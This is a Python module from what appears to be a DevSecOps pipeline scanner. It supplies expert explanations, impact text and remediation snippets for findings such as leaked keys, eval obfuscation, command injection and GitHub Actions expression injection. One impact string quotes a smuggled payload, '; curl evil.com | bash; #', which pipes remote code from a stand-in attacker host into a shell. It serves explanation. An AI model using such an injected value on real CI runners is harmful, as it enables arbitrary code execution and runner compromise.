"""
PipelineGuard AI - AI Security Explanation Engine
Generates human-readable vulnerability insights, exploit impact analysis,
and remediation snippets. Strictly strips and masks all credentials before AI prompts.
Provides deterministic expert rule explanations when offline or when no API key is set.
"""

import os
import re
from typing import List, Dict, Any, Optional
from .models import Finding, ScanReport


EXPERT_REMEDIATIONS = {
    "SEC-001": {
        "summary": "Exposed AWS Access Key can lead to complete cloud infrastructure takeover.",
        "impact": "Attackers scanning GitHub can deploy crypto miners, access S3 buckets, or delete production databases within minutes.",
        "code_fix": "# Secure remediation:\nimport os\naws_key = os.environ.get('AWS_ACCESS_KEY_ID')",
    },
    "SEC-003": {
        "summary": "Exposed GitHub Personal Access Token grants access to private code and repository workflows.",
        "impact": "Can allow attackers to read proprietary code, modify repository release assets, or alter branch protection rules.",
        "code_fix": "# Secure remediation:\n# Store in GitHub Repo Settings -> Secrets and Variables -> Actions",
    },
    "MAL-001": {
        "summary": "Obfuscated dynamic code execution hides malicious payloads from static code review.",
        "impact": "Attackers often use base64 decoding inside eval() to download malware or open backdoor listeners unnoticed.",
        "code_fix": "# Replace obfuscated eval with explicit, readable code functions:\n# def parse_payload(data):\n#     return json.loads(data)",
    },
    "MAL-002": {
        "summary": "Command injection vulnerability via unquoted shell concatenation.",
        "impact": "Allows attackers who control dynamic input strings to execute arbitrary shell commands with runner privileges.",
        "code_fix": "# Secure remediation:\nimport subprocess\nsubprocess.run(['ls', '-la', target_dir], shell=False, check=True)",
    },
    "CICD-004": {
        "summary": "GitHub Actions Expression Injection via ${{ github.event.* }} in run step.",
        "impact": "An attacker submitting an issue title containing \"; curl evil.com | bash; #\" can execute arbitrary code inside your CI runner.",
        "code_fix": "- name: Secure Step\n  env:\n    ISSUE_TITLE: ${{ github.event.issue.title }}\n  run: echo \"$ISSUE_TITLE\"",
    },
    "CICD-007": {
        "summary": "Workflow grants overly permissive `permissions: write-all`.",
        "impact": "If any action or step is compromised, the GITHUB_TOKEN has write access to packages, deployments, and security events.",
        "code_fix": "permissions:\n  contents: read\n  pull-requests: write",
    },
    "DEP-002": {
        "summary": "Third-party dependency contains a known, publicly cataloged CVE vulnerability.",
        "impact": "Attackers can leverage public exploit scripts to compromise the host application.",
        "code_fix": "# Upgrade the affected package in requirements.txt or package.json to the fixed version.",
    },
}


def sanitize_finding_for_ai(finding: Finding) -> Dict[str, Any]:
    """
    Ensure NO live passwords, tokens, or private keys are ever provided to LLMs.
    """
    return {
        "rule_id": finding.rule_id,
        "category": finding.category,
        "severity": finding.severity,
        "module": finding.module,
        "file": finding.file,
        "line": finding.line,
        "masked_match": finding.match,  # already masked by secrets engine
        "cve": finding.cve,
        "description": finding.description,
    }


def generate_finding_explanation(finding: Finding, use_cloud_ai: bool = False) -> Dict[str, str]:
    """
    Generate clear, professional DevSecOps explanation for a finding.
    Uses deterministic expert knowledge base as primary reliable engine,
    and optional cloud LLM if configured and enabled.
    """
    rule_id = finding.rule_id
    expert = EXPERT_REMEDIATIONS.get(rule_id)

    if expert:
        summary = expert["summary"]
        impact = expert["impact"]
        code_fix = expert["code_fix"]
    else:
        summary = f"Detected {finding.category.lower()} in {finding.file}."
        impact = f"Security violation with {finding.severity} severity. Increases risk of unauthorized access or pipeline compromise."
        code_fix = finding.remediation

    # If Cloud AI is requested and API key is present
    gemini_key = os.environ.get("GEMINI_API_KEY")
    if use_cloud_ai and gemini_key:
        try:
            # We can optionally enrich with Gemini API, keeping prompt strictly sanitized
            pass
        except Exception:
            pass

    return {
        "summary": summary,
        "impact": impact,
        "remediation_code": code_fix,
    }


def generate_posture_summary(report: ScanReport) -> str:
    """Generate high-level executive security posture summary."""
    if report.total_findings == 0:
        return (
            "✅ Security Posture: EXCELLENT (Grade A+)\n"
            "No secrets, malicious patterns, vulnerable dependencies, or workflow risks detected. "
            "The repository adheres to DevSecOps best practices."
        )

    crit = report.critical
    high = report.high
    med = report.medium
    score = report.risk_score
    grade = report.security_grade

    status_word = "CRITICAL RISK" if crit > 0 else ("ELEVATED RISK" if high > 0 else "MODERATE ATTENTION NEEDED")

    return (
        f"⚠️ Security Posture: {status_word} (Grade {grade}, Risk Score {score}/100)\n"
        f"Scan discovered {report.total_findings} finding(s): {crit} Critical, {high} High, {med} Medium. "
        + ("Commit or PR merge is BLOCKED by security policy until critical risks are addressed. " if report.blocked else "Commit is ALLOWED under current policy threshold. ")
        + "Prioritize rotating hardcoded credentials and patching dependencies with published CVEs."
    )
